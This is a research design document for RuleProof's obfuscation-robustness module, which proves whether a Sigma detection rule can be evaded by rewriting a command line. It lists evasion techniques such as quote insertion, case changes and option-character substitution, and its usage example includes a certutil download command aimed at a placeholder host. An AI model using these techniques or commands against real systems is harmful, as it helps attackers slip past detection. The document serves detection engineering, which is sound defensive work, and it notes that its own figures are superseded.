# Obfuscation-robustness of detection rules

> **Superseded figures.** The numbers and witnesses in this document come from an obfuscation
> model that did not match ArgFuscator's generator: 220 of its 229 reported witnesses are not
> generator outputs. See [the correction record](../robustness-correction.md) for the audit and the
> corrected figures; this document is kept unchanged below for the record.

> Status: research extension, developed on an isolated branch. It is **not** part of the
> Computers & Security submission (COSE-D-26-07858) and changes none of the submitted claims,
> code paths, results or manuscript. It builds on the submitted engine.

## The question

Published RuleProof answers questions about a rule over *every* event in a declared reference
semantics, but it treats a field value such as `CommandLine` as an opaque string. A real adversary
does not supply arbitrary strings. To evade a process-creation rule they keep running the same
tool with the same effect, but rewrite its command line into a surface form the rule's substring
and wildcard matching no longer catches — case changes, characters the tool ignores, quotation
marks the parser strips, alternative option-lead characters (MITRE ATT&CK T1027.010, command-line
obfuscation). The practical question a detection engineer has is:

> I wrote a rule and it catches this attack command. Can the attacker obfuscate that command into
> an execution-equivalent form my rule misses — and can you *prove* it either way, rather than
> testing a few variants?

This module answers it. Given a rule `R`, a concrete event `e` that `R` matches, a target string
field (default `CommandLine`), and a declared obfuscation model `tau`, it decides

* **EVADABLE** — a concrete obfuscated command the rule misses, confirmed by the independent
  matcher; or
* **ROBUST** — *every* form in the (infinite) obfuscation closure `tau(c)` is still matched,
  proved by automata emptiness and recorded as an independently checkable certificate; or
* **UNDETERMINED** — with a reason, when the rule's target-field detection is outside the regular
  fragment, a field it must fix is outside the reference semantics, or a budget is exhausted.

## Why it is decidable

Each obfuscation technique is modelled as a **regular closure**: `tau(c)` — the set of surface
forms the technique can produce from the command `c` — is a regular language, built as a Thompson
NFA over `CharSet` (`ruleproof/obfuscation.py`). A Sigma string atom (`contains`, `startswith`,
wildcards, …) is already a regular language in RuleProof, compiled to the same kind of automaton.

Fix every field of `e` except the target; the rule's firing condition then reduces to a Boolean
formula `phi` over target-field atoms. The rule misses a command `x` exactly when `phi(x)` is
false, so an evasion is a member of

```
tau(c)  ∩  ¬phi .
```

Put `¬phi` in disjunctive normal form; each term is a conjunction of atom literals, and
`tau(c) ∩ term` is an emptiness/witness query that RuleProof's existing product engine
(`ruleproof/product.py`) decides exactly — positive automata intersected, negative automata
complemented by lazy determinisation. The rule is robust iff every term is empty. Because the
closure is regular, one emptiness check settles the whole infinite set of forms; there is no
sampling.

## What is proved, and what is assumed

The decision procedure is exact up to its explicit budget. The one external assumption is the
**execution-equivalence** of the forms in `tau(c)`: that an obfuscated command really runs the same
action. RuleProof executes no binaries and never asserts it has verified this. Each obfuscation
class (`ruleproof/obfuscation.py`) records its equivalence assumption and public provenance:

| class | assumption | provenance |
|---|---|---|
| `char_insertion` | the tool discards the inserted code points while parsing; they remain in the logged command line | ArgFuscator per-executable validated models; Beukema, Windows command-line obfuscation |
| `quote_insertion` | paired quotes enclosing no separator are removed by `CommandLineToArgvW`/cmd.exe | Microsoft parsing rules; ArgFuscator; AMIDES schtask evasion |
| `random_case` | the token is parsed case-insensitively | Windows path resolution; ArgFuscator |
| `option_char_substitution` | the tool accepts the substituted option-lead character | ArgFuscator per-executable validated models |
| `exe_drop` | Windows resolves a bare image name by appending `.exe` | Windows image resolution; AMIDES adwind evasion |

Direction of soundness, relied on throughout:

* **ROBUST is a universal claim** proved by emptiness. If the implemented `tau` *over-approximates*
  the real attacker's closure (`tau_real(c) ⊆ tau(c)`), a robustness proof for `tau` implies
  robustness for `tau_real`. Over-approximating the attacker therefore keeps ROBUST **sound**; it
  only risks being conservative (calling a rule evadable when the real tool would not accept the
  form).
* **An EVADABLE witness** must be a genuine member of the declared class. The closure constructors
  emit only members of the class they name; the caller re-confirms the rule misses the witness
  with the independent matcher. The remaining obligation — that the witness executes as `c` — is
  the declared assumption, reported, never asserted as verified.

To make every reported evasion defensible rather than hypothetical, the per-tool classes are
**gated by ArgFuscator's binary-validated model for the command's actual executable**
(`experiments/robustness/argfuscator_profiles.py`): an evasion of a `certutil` command is produced
only under the transformations ArgFuscator validated against `certutil`. The equivalence then
rests on ArgFuscator's published, independently produced validation, not on an assumption that all
tools behave alike.

### Trusted base

Fixing the non-target atoms uses the solver's atom semantics; RuleProof's validated invariant is
that the solver and the independent matcher agree on atom truth (the project's solver-vs-matcher
and matcher-contract test suites). Because every EVADABLE witness is re-confirmed by the matcher, a
reported evasion does not depend on the projection being faithful. A ROBUST verdict does depend on
it, and is the translation that remains trusted (as in the submitted certificate work); the rest —
the DNF, the closure, the atom automata, the emptiness — is re-derived and re-checked by an
independent program.

## Scope

* The target-field detection must be `str`/`regex` atoms (the regular fragment). Keyword,
  `base64`, numeric or unsupported-regex command-line atoms are reported UNDETERMINED.
* Only transformations that survive into the *invoked program's own* logged command line are
  modelled, because that is the string a process-creation sensor records and the rule is evaluated
  against. Shell-layer tricks whose effect is normalised away before the child process is logged
  are excluded.
* The regular closures cover character- and token-local techniques. Richer equivalences —
  option **aliasing** (`-O` ↔ `--remote-name`), argument **reordering**, numeric **value
  representation** — are not regular string closures and are out of scope; see the AMIDES
  fidelity analysis, which reports exactly which real evasions this covers and which it does not.

## Certificates

A ROBUST verdict carries a self-describing certificate (`ruleproof-robustness-cert-v1`): the rule
document and its SHA-256, the fixed event, the target field, the declared profile, and the
projected condition `phi`. `independent/robustness-checker/check_robustness.py` re-derives the
negation and its DNF, rebuilds the obfuscation closure and the atom automata, and re-verifies each
term empty — with its own code, sharing nothing with the solver's search. It CONFIRMS a genuine
certificate and REFUTES a forged one (e.g. a robustness claim re-labelled with a profile that in
fact evades). Robustness certificates are not in the Coq-extracted fragment; this is an independent
re-derivation and emptiness check, stated as such.

## Using it

```bash
python -m ruleproof.robustness RULE.yml \
    --command 'certutil.exe -urlcache -f http://host/x out' \
    --classes quote_insertion,option_char_substitution
# -> EVADABLE, with the obfuscated command and the equivalence it assumes

python -m ruleproof.robustness RULE.yml --event EVENT.json \
    --classes random_case --cert cert.json
python independent/robustness-checker/check_robustness.py cert.json   # CONFIRMED / REFUTED
```

See [`experiments/robustness/`](../../experiments/robustness/) for the corpus evaluation and the
`windash`-gap and AMIDES-fidelity analyses, and
[`docs/robustness-evaluation.md`](../robustness-evaluation.md) for results.
